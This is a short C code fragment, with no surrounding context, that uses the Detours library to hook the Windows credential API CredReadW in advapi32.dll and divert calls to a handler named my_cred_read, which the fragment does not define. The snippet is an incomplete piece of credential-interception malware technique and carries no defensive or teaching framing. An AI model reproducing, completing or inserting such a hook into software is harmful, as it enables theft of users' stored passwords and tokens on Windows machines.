#include <windows.h>
#include <detours.h>
void install_hook() {
    HMODULE h = GetModuleHandleA("advapi32.dll");
    PVOID target = GetProcAddress(h, "CredReadW");
    DetourTransactionBegin();
    DetourAttach(&target, my_cred_read);
    DetourTransactionCommit();
}
